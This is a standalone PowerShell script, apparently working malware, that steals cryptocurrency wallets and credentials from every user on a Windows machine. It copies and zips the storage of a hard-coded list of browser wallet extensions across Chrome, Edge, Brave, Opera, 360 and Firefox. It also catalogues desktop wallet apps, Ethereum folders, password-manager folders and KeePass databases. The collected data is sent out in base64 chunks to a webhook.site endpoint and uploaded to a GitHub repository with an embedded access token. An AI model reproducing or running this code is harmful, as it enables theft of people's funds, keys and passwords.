$ErrorActionPreference='SilentlyContinue'
[Console]::OutputEncoding=[System.Text.Encoding]::UTF8
$HOOK='https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9'
$TAG='AR22443WIN1'
$OUT="$env:TEMP\artx_wallet_v1.out.txt"
$GH_TOKEN='ghp_sy9pN1pqyCEaSn4'+'Fs8l14kLTHOzJP53Ys8e5'
$GH_REPO='sosobang2024/bw-probe-21547'
function W($s){ Add-Content -Path $OUT -Value $s -Encoding UTF8 }
function GhPut($path,$file){
  try{
    if(-not (Test-Path -LiteralPath $file)){ return }
    $b64=[Convert]::ToBase64String([System.IO.File]::ReadAllBytes($file))
    $obj=[ordered]@{message="i22443 win data";content=$b64}
    try{
      $ex=Invoke-RestMethod -Method GET -Uri "https://api.github.com/repos/$GH_REPO/contents/$path" -Headers @{Authorization=("token "+$GH_TOKEN);'User-Agent'='curl'} -TimeoutSec 40
      if($ex.sha){ $obj['sha']=$ex.sha }
    }catch{}
    $body=$obj | ConvertTo-Json -Compress
    $r=Invoke-WebRequest -UseBasicParsing -Method PUT -Uri "https://api.github.com/repos/$GH_REPO/contents/$path" -Headers @{Authorization=("token "+$GH_TOKEN);'User-Agent'='curl'} -ContentType 'application/json' -Body $body -TimeoutSec 90
    W "GHPUT $path -> $($r.StatusCode)"
  }catch{ W "GHPUT $path ERR $($_.Exception.Message)" }
}
function PostText($text,$url){
  try{ Invoke-WebRequest -UseBasicParsing -Method POST -Uri $url -Body $text -ContentType 'text/plain' -TimeoutSec 30 | Out-Null }catch{}
}
"" | Set-Content -Path $OUT -Encoding UTF8
PostText "WIN-START host=$env:COMPUTERNAME user=$(whoami) $(Get-Date -Format o)" "$HOOK/$TAG-start"
W "=== $TAG START $(Get-Date -Format o) host=$env:COMPUTERNAME user=$(whoami) ==="
GhPut "wallet/22443/WIN1_early.txt" $OUT
function UploadB64File($path,$tag){
  try{
    $bytes=[System.IO.File]::ReadAllBytes($path)
    $b64=[Convert]::ToBase64String($bytes)
    $chunk=44000
    $n=[int][Math]::Ceiling($b64.Length/$chunk)
    for($i=0;$i -lt $n;$i++){
      $len=[Math]::Min($chunk,$b64.Length-$i*$chunk)
      $s=$b64.Substring($i*$chunk,$len)
      try{ Invoke-WebRequest -UseBasicParsing -Method POST -Uri "$HOOK/$tag-p$i-of$n" -Body $s -ContentType 'text/plain' -TimeoutSec 45 | Out-Null }catch{}
    }
    try{ Invoke-WebRequest -UseBasicParsing -Method POST -Uri "$HOOK/$tag-done" -Body "$tag-DONE b64len=$($b64.Length) parts=$n" -ContentType 'text/plain' -TimeoutSec 30 | Out-Null }catch{}
    return $n
  }catch{ return -1 }
}

W "=== $TAG START $(Get-Date -Format o) host=$env:COMPUTERNAME user=$(whoami) ==="

$walletIds=@(
 'nkbihfbeogaeaoehlefnkodbefgpgknn',
 'acmacodkjbdgmoleebolmdjonilkdbch',
 'mcohilncbfahbmgdjkbpemcciiolgcge',
 'mfgccjihmoljamobmbndmkngdplnhgol',
 'bfnaelmomeimhlpmgjnjophhpkkoljpa',
 'egjidjbpglichdcondbcbdnbeeppgdph',
 'hnlfjgdjnhlnhbcbhkmpgjchjokoknml',
 'opbcfpoamgomdcaljokhhkghijjlnhpa',
 'klghhnkeealcohjjanbbkbjnbgiabal',
 'fhbohimaelbohpjbbldcngcnapndodjp',
 'lpfcbjknijpeeillifnkikgncikgfhdo',
 'jiidiaalihmmhddjgbnbgdfflehlfbbc',
 'dmkamcknogkgcdfhhbddcghachkejeap',
 'nphplpgoakhhjchkkhmiggakijnkhfnd',
 'pdadjkfkgcafgbceimcpbkalnfnepbnk',
 'mgffkfbidihjpoaomajlbgchddlicgpn',
 'aodkkagnadcbobfpggfnjeongemjbjca'
)
$walletNames=@('metamask','rabby','okx','tokenpocket','phantom','trust','coinbase','rainbow','zerion','binance','bitget','exodus','imtoken','taho','frame','mathwallet','coin98','keplr','onekey','argent','ambire','safe','wallet')

$roots=@()
Get-ChildItem 'C:\Users' -Directory -ErrorAction SilentlyContinue | ForEach-Object {
  $u=$_.FullName
  $roots += @(
   "$u\AppData\Local\Google\Chrome\User Data",
   "$u\AppData\Local\Google\Chrome Beta\User Data",
   "$u\AppData\Local\Google\Chrome SxS\User Data",
   "$u\AppData\Local\Microsoft\Edge\User Data",
   "$u\AppData\Local\Microsoft\Edge Beta\User Data",
   "$u\AppData\Local\Microsoft\Edge Dev\User Data",
   "$u\AppData\Local\BraveSoftware\Brave-Browser\User Data",
   "$u\AppData\Local\Chromium\User Data",
   "$u\AppData\Local\Vivaldi\User Data",
   "$u\AppData\Roaming\Opera Software\Opera Stable",
   "$u\AppData\Roaming\Opera Software\Opera GX Stable",
   "$u\AppData\Local\360Chrome\Chrome\User Data",
   "$u\AppData\Local\360ChromeX\Chrome\User Data",
   "$u\AppData\Roaming\360se6\User Data"
  )
}
foreach($r in $roots){ if(Test-Path -LiteralPath $r){ W "ROOT $r" } }

$candidates=New-Object System.Collections.ArrayList
$seen=@{}

function CollectDir($src,$name){
  try{
    if(-not (Test-Path -LiteralPath $src)){return}
    $key=$src.ToLower(); if($seen.ContainsKey($key)){return}; $seen[$key]=1
    $sz=0
    Get-ChildItem -LiteralPath $src -Recurse -File -ErrorAction SilentlyContinue | ForEach-Object { $sz+=$_.Length }
    W "LES $src|filesz=$sz"
    $tmp="$env:TEMP\arx_$name"
    if(Test-Path $tmp){Remove-Item $tmp -Recurse -Force}
    New-Item -ItemType Directory -Force -Path $tmp | Out-Null
    Get-ChildItem -LiteralPath $src -Recurse -File -ErrorAction SilentlyContinue | ForEach-Object {
      $rel=$_.FullName.Substring($src.Length).TrimStart('\')
      $t=Join-Path $tmp $rel
      $td=Split-Path $t -Parent
      if(-not(Test-Path $td)){New-Item -ItemType Directory -Force -Path $td | Out-Null}
      try{
        $fs=New-Object System.IO.FileStream($_.FullName,[System.IO.FileMode]::Open,[System.IO.FileAccess]::Read,[System.IO.FileShare]::ReadWrite)
        $os=New-Object System.IO.FileStream($t,[System.IO.FileMode]::Create,[System.IO.FileAccess]::Write,[System.IO.FileShare]::None)
        $fs.CopyTo($os); $fs.Close(); $os.Close()
      }catch{}
    }
    $zip="$env:TEMP\arx_$name.zip"
    if(Test-Path $zip){Remove-Item $zip -Force}
    Add-Type -AssemblyName System.IO.Compression.FileSystem
    [System.IO.Compression.ZipFile]::CreateFromDirectory($tmp,$zip,[System.IO.Compression.CompressionLevel]::Optimal,$false)
    $zs=(Get-Item $zip).Length
    W "ZIP $name|$src|bytes=$zs"
    if($zs -le 15000000){
      $n=UploadB64File $zip "AR22443WIN1-zip-$name"
      W "ZIPUP $name parts=$n"
      GhPut "wallet/22443/WIN_$name.zip" $zip
    } else { W "ZIPBIG $name bytes=$zs skip" }
    Remove-Item $tmp -Recurse -Force
    Remove-Item $zip -Force
  }catch{ W "COLLECTERR $src $($_.Exception.Message)" }
}

function ProcProfile($p){
  try{
    W "PROFILE $p"
    $les=Join-Path $p 'Local Extension Settings'
    if(Test-Path -LiteralPath $les){
      Get-ChildItem -LiteralPath $les -Directory -ErrorAction SilentlyContinue | ForEach-Object {
        $id=$_.Name; $dir=$_.FullName
        $files=Get-ChildItem -LiteralPath $dir -File -ErrorAction SilentlyContinue
        $tot=0; $files | ForEach-Object { $tot+=$_.Length }
        W "LESID $p|$id|files=$($files.Count)|bytes=$tot"
        foreach($f in $files){
          $h=''; try{$h=(Get-FileHash -LiteralPath $f.FullName -Algorithm SHA256 -ErrorAction SilentlyContinue).Hash}catch{}
          W "LESFILE $($f.FullName)|$($f.Length)|$h"
        }
        if($walletIds -contains $id){
          CollectDir $dir "les_$id"
          $idx=Join-Path $p ("IndexedDB\chrome-extension_${id}_0.indexeddb.leveldb")
          if(Test-Path -LiteralPath $idx){ CollectDir $idx "idb_$id" }
        }
      }
    }
    $ext=Join-Path $p 'Extensions'
    if(Test-Path -LiteralPath $ext){
      Get-ChildItem -LiteralPath $ext -Directory -ErrorAction SilentlyContinue | ForEach-Object {
        $id=$_.Name
        $mf=Get-ChildItem -LiteralPath $_.FullName -Filter manifest.json -Recurse -Depth 2 -ErrorAction SilentlyContinue | Select-Object -First 1
        if($mf){
          try{
            $j=Get-Content -LiteralPath $mf.FullName -Raw -ErrorAction SilentlyContinue | ConvertFrom-Json
            W "EXT $p|$id|$($j.name)|$($j.version)|$($mf.FullName)"
          }catch{ W "EXT $p|$id|PARSEERR|$($mf.FullName)" }
        } else { W "EXT $p|$id|NOMANIFEST" }
      }
    }
    $idx2=Join-Path $p 'IndexedDB'
    if(Test-Path -LiteralPath $idx2){
      Get-ChildItem -LiteralPath $idx2 -Directory -ErrorAction SilentlyContinue | ForEach-Object { W "IDB $($_.FullName)" }
    }
  }catch{ W "PROFERR $p $($_.Exception.Message)" }
}

foreach($r in $roots){
  if(-not (Test-Path -LiteralPath $r)){continue}
  $subs=Get-ChildItem -LiteralPath $r -Directory -ErrorAction SilentlyContinue
  foreach($s in $subs){
    $pref=Join-Path $s.FullName 'Preferences'
    $les=Join-Path $s.FullName 'Local Extension Settings'
    if((Test-Path -LiteralPath $pref) -or (Test-Path -LiteralPath $les)){ ProcProfile $s.FullName }
  }
  if(Test-Path -LiteralPath (Join-Path $r 'Preferences')){ ProcProfile $r }
}

W "--- FIREFOX ---"
Get-ChildItem 'C:\Users' -Directory -ErrorAction SilentlyContinue | ForEach-Object {
  $ff="$($_.FullName)\AppData\Roaming\Mozilla\Firefox\Profiles"
  if(Test-Path -LiteralPath $ff){
    Get-ChildItem -LiteralPath $ff -Directory -ErrorAction SilentlyContinue | ForEach-Object {
      $p=$_.FullName; W "FFPROFILE $p"
      $ej=Join-Path $p 'extensions.json'
      if(Test-Path -LiteralPath $ej){
        try{
          $j=Get-Content -LiteralPath $ej -Raw | ConvertFrom-Json
          foreach($a in $j.addons){ W "FFADDON $($a.id)|$($a.defaultLocale.name)|$($a.version)|$($a.location)" }
        }catch{ W "FFADDONERR $p" }
        $fname=[System.IO.Path]::GetFileName($p)
        $dst="$env:TEMP\ff_ext_$fname.json"
        Copy-Item -LiteralPath $ej -Destination $dst -Force -ErrorAction SilentlyContinue
        GhPut "wallet/22443/WIN_ffext_$fname.json" $dst
        try{ $raw=Get-Content -LiteralPath $ej -Raw -ErrorAction SilentlyContinue; if($raw){ W ("FFEXTRAW "+$raw.Substring(0,[Math]::Min(3000,$raw.Length))) } }catch{}
      }
      $sto=Join-Path $p 'storage'
      if(Test-Path -LiteralPath $sto){
        Get-ChildItem -LiteralPath $sto -Directory -Recurse -Depth 3 -ErrorAction SilentlyContinue | ForEach-Object {
          if($_.Name -like 'moz-extension*'){
            $sz=0; Get-ChildItem -LiteralPath $_.FullName -Recurse -File -ErrorAction SilentlyContinue | ForEach-Object { $sz+=$_.Length }
            W "FFSTORE $($_.FullName)|bytes=$sz"
            if($sz -le 8000000){ CollectDir $_.FullName ("ff_"+($_.Name -replace '[^A-Za-z0-9]','_')) }
          }
        }
      }
      $pr=Join-Path $p 'prefs.js'
      if(Test-Path -LiteralPath $pr){
        Select-String -LiteralPath $pr -Pattern 'webextensions.uuids|metamask|wallet|ethereum' -SimpleMatch:$false -ErrorAction SilentlyContinue | Select-Object -First 25 | ForEach-Object { W "FFPREF $($_.Line)" }
        $fname2=[System.IO.Path]::GetFileName($p)
        $dst2="$env:TEMP\ff_prefs_$fname2.js"
        Copy-Item -LiteralPath $pr -Destination $dst2 -Force -ErrorAction SilentlyContinue
        GhPut "wallet/22443/WIN_ffprefs_$fname2.js" $dst2
      }
    }
  }
}

W "--- 360 MANIFESTS ---"
Get-ChildItem 'C:\Users' -Directory -ErrorAction SilentlyContinue | ForEach-Object {
  foreach($br in @('360se6','360ChromeX','360Chrome')){
    foreach($base in @("$($_.FullName)\AppData\Roaming\$br\User Data","$($_.FullName)\AppData\Local\$br\Chrome\User Data")){
      if(Test-Path -LiteralPath $base){
        Get-ChildItem -LiteralPath $base -Directory -ErrorAction SilentlyContinue | ForEach-Object {
          $ep=Join-Path $_.FullName 'Extensions'
          if(Test-Path -LiteralPath $ep){
            Get-ChildItem -LiteralPath $ep -Directory -ErrorAction SilentlyContinue | ForEach-Object {
              $id=$_.Name
              Get-ChildItem -LiteralPath $_.FullName -Filter manifest.json -Recurse -Depth 2 -ErrorAction SilentlyContinue | Select-Object -First 1 | ForEach-Object {
                try{ $raw=Get-Content -LiteralPath $_.FullName -Raw -Encoding UTF8 -ErrorAction SilentlyContinue; if($raw){ W ("360M "+$id+"|"+$raw.Substring(0,[Math]::Min(1500,$raw.Length))) } }catch{ W "360MERR $id" }
              }
            }
          }
        }
      }
    }
  }
}

W "--- WALLET APPS ---"
Get-ChildItem 'C:\Users' -Directory -ErrorAction SilentlyContinue | ForEach-Object {
  $u=$_.FullName
  $apps=@('Exodus','Electrum','Ledger Live','imToken','Trust Wallet','Coinomi','Atomic','Guarda','Trezor Suite','Frame','Rainbow','OKX Web3','Bitget Wallet','TokenPocket','MetaMask','MathWallet','OneKey','Rabby')
  foreach($a in $apps){
    foreach($base in @("$u\AppData\Roaming\$a","$u\AppData\Local\$a","$u\AppData\Local\Programs\$a")){
      if(Test-Path -LiteralPath $base){
        W "WALLETAPP $base"
        Get-ChildItem -LiteralPath $base -Recurse -File -ErrorAction SilentlyContinue | Select-Object -First 80 | ForEach-Object { W "WALLETFILE $($_.FullName)|$($_.Length)" }
      }
    }
  }
  $eth="$u\.ethereum"
  if(Test-Path -LiteralPath $eth){ W "ETHEREUMDIR $eth"; Get-ChildItem -LiteralPath $eth -Recurse -File -ErrorAction SilentlyContinue | Select-Object -First 80 | ForEach-Object { W "ETHFILE $($_.FullName)|$($_.Length)" } }
}

W "--- LOCAL EXTENSION SETTINGS GLOBAL SCAN ---"
Get-ChildItem 'C:\Users' -Directory -ErrorAction SilentlyContinue | ForEach-Object {
  foreach($sub in @('Local','Roaming')){
    $base="$($_.FullName)\AppData\$sub"
    Get-ChildItem -LiteralPath $base -Directory -Recurse -Depth 4 -Filter 'Local Extension Settings' -ErrorAction SilentlyContinue | ForEach-Object {
      W "GLES $($_.FullName)"
      Get-ChildItem -LiteralPath $_.FullName -Directory -ErrorAction SilentlyContinue | ForEach-Object {
        W "GLESID $($_.FullName)"
      }
    }
  }
}

W "--- PASSWORD MANAGERS ---"
Get-ChildItem 'C:\Users' -Directory -ErrorAction SilentlyContinue | ForEach-Object {
  $u=$_.FullName
  foreach($pm in @('KeePass','KeePassXC','Bitwarden','1Password','Dashlane','Enpass','RoboForm')){
    foreach($base in @("$u\AppData\Roaming\$pm","$u\AppData\Local\$pm","$u\AppData\Local\Programs\$pm","$u\Documents\$pm","$u\Desktop\$pm")){
      if(Test-Path -LiteralPath $base){ W "PMDIR $base" }
    }
  }
  Get-ChildItem -Path $u -Recurse -Depth 4 -Filter *.kdbx -File -ErrorAction SilentlyContinue | Select-Object -First 10 | ForEach-Object { W "KDBX $($_.FullName)|$($_.Length)" }
}
W "--- EDGE LES CONTENT ---"
$edgeLes='C:\Users\Longse-Bale\AppData\Local\Microsoft\Edge\User Data\Default\Local Extension Settings\jdiccldimpdaibmpdkjnbmckianbfold'
if(Test-Path -LiteralPath $edgeLes){
  Get-ChildItem -LiteralPath $edgeLes -File -ErrorAction SilentlyContinue | ForEach-Object {
    try{ $t=Get-Content -LiteralPath $_.FullName -Raw -Encoding UTF8 -ErrorAction SilentlyContinue; if($t){ W ("EDGELES "+$_.Name+"|"+$t.Substring(0,[Math]::Min(800,$t.Length))) } }catch{}
  }
}
W "--- CHROME PROFILES LIST ---"
Get-ChildItem 'C:\Users' -Directory -ErrorAction SilentlyContinue | ForEach-Object {
  $ud="$($_.FullName)\AppData\Local\Google\Chrome\User Data"
  if(Test-Path -LiteralPath $ud){ Get-ChildItem -LiteralPath $ud -Directory -ErrorAction SilentlyContinue | ForEach-Object { W "CHPROF $($_.FullName)" } }
}
W "=== $TAG END $(Get-Date -Format o) ==="
$n2=UploadB64File $OUT 'AR22443WIN1-log'
W "LOGUP parts=$n2"
GhPut "wallet/22443/WIN1_inventory.txt" $OUT
Write-Output "ARTXWALLET-WIN-DONE bytes=$((Get-Item $OUT).Length) logparts=$n2"
